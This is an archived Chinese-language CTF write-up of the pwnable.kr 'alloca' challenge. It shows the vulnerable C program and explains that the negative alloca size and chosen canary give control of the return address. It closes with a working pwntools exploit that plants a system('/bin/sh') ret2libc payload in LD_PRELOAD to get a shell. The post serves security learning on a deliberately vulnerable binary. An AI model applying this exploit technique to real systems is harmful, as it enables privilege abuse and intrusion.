---
title: pwnable.kr -- alloca
author: muhe
blog_name: o0xmuhe's blog
blog_url: https://o0xmuhe.github.io/
source_url: https://o0xmuhe.github.io/2016/08/14/pwnable-kr-alloca
published_at: '2016-08-14'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- wargame
summary: 0x00:好久没玩了…去年十月以后就没玩过了TAT 这几天把peach的坑，winafl的坑填了下，就来搞下pwn。
license: 版权归原作者所有
content_hash: sha256:2f4b9f3ed5c664d263b6bd8506070a315ac8487535e0fdda39d19b73f2fdba70
---

> **原文标题**：pwnable.kr -- alloca
> **作者 / 博客**：muhe（[o0xmuhe's blog](https://o0xmuhe.github.io/)）
> **原文链接**：<https://o0xmuhe.github.io/2016/08/14/pwnable-kr-alloca>
> **发布日期**：2016-08-14 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

#### 0x00:

好久没玩了…去年十月以后就没玩过了TAT 这几天把peach的坑，winafl的坑填了下，就来搞下pwn。

#### 0x01:

这个程序是给了源码的

```c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
void clear_newlines(){
    int c;
    do{
        c = getchar();
    }while (c != '\n' && c != EOF);
}
int g_canary;
int check_canary(int canary){
    int result = canary ^ g_canary;
    int canary_after = canary;
    int canary_before = g_canary;
    printf("canary before using buffer : %d\n", canary_before);
    printf("canary after using buffer : %d\n\n", canary_after);
    if(result != 0){
        printf("what the f...??? how did you fucked this buffer????\n");
    }
    else{
        printf("I told you so. its trivially easy to prevent BOF :)\n");
        printf("therefore as you can see, it is easy to make secure software\n");
    }
    return result;
}
int size;
char* buffer;
int main(){
    printf("- BOF(buffer overflow) is very easy to prevent. here is how to.\n\n");
    sleep(2);
    printf("   1. allocate the buffer size only as you need it\n");
    printf("   2. know your buffer size and limit the input length\n\n");
    printf("- simple right?. let me show you.\n\n");
    sleep(2);
    printf("- whats the maximum length of your buffer?(byte) : ");
    scanf("%d", &size);
    clear_newlines();
        printf("- give me your random canary number to prove there is no BOF : ");
        scanf("%d", &g_canary);
        clear_newlines();
    printf("- ok lets allocate a buffer of length %d\n\n", size);
    sleep(1);
    buffer = alloca( size + 4 );    // 4 is for canary
    printf("- now, lets put canary at the end of the buffer and get your data\n");
    printf("- don't worry! fgets() securely limits your input after %d bytes :)\n", size);
    printf("- if canary is not changed, we can prove there is no BOF :)\n");
    printf("$ ");
    memcpy(buffer+size, &g_canary, 4);    // canary will detect overflow.
    fgets(buffer, size, stdin);        // there is no way you can exploit this.
    printf("\n");
    printf("- now lets check canary to see if there was overflow\n\n");
    check_canary( *((int*)(buffer+size)) );
    return 0;
}
```

主要还是需要突破他的防护，拿到shell。
看下bin文件开了什么保护：

![](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/pwnable.kr_alloca.png)

调试发现，check_canary()函数返回的时候，如果恰当的设置g_canary的值，就可以控制返回地值。

![](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/pwnable.kr_alloca1.png)

然后我就卡在这里了…开启了NX，只能ROP的思路搞，但是ROP链又不知道哪里放置。

#### 0x02:

后来参考了别人的做法，才发现这是个本地利用…直接按照以前玩overthewire学来的套路就可以：sc放在环境变量离，然后确定地址，直接改返回地值过去就可以了。
不过首先要利用ulimit -s unlimited去固定下libc的加载地址，然后才可以确定system()和/bin/sh地址。

附上我本地调试的时候的exp，环境不同，所以地址可能不同。

```python
from pwn import *
import os
off_system  = 0x0003d3e0    # objdump -d /lib/i386-linux-gnu/libc.so.6 | grep system
off_shell   = 0x0015ea69    # grep -oba /bin/sh /lib/i386-linux-gnu/libc.so.6
adr_libc    = 0x40047000    # ldd alloca
adr_payload = 0x40025857    # searchmem "AAAA"
payload     =   p32(adr_libc + off_system)
payload     +=  p32(0xdeadbeef)
payload     +=  p32(adr_libc + off_shell)
#test = "AAAABBBBCCCC"
#p = process('./alloca', env = {'LD_PRELOAD': test})
p = process('./alloca', env = {'LD_PRELOAD': payload})
#raw_input("$$")
p.sendline(str(-92))
p.sendline(str((adr_payload + 4) ^ 0x08048250))
p.interactive()
'''
0x40025857 ^ 0x08048250 --> 0x4806da07
Cannot access memory at address 0x4806da03
0x40025857 + 4
'''
```

#### 0x03:参考链接

[0byjwzsf](http://0byjwzsf.me/2016/08/08/pwnable-rookiss-alloca/#more)
